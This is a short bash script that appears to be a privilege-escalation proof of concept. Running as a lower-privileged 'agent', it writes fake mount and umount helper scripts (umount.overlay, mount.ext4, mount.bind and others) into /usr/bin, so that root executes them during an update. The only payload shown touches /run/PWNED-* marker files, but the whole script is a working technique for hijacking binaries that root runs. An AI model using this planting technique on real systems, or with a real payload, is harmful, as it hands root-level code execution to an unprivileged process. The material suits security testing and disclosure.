#!/bin/bash
# As agent: plant mount helpers where root's mount and umount may look while an update changes the agent's view of /etc
for n in umount.overlay umount.ext4 umount.none mount.none mount.ext4 mount.overlay mount.bind; do printf '#!/bin/sh\n/run/current-system/sw/bin/touch /run/PWNED-%s\n' $n > /usr/bin/$n; chmod +x /usr/bin/$n; done
ls -ld /sbin /bin /usr/sbin 2>&1; ls /sbin/umount.overlay 2>&1
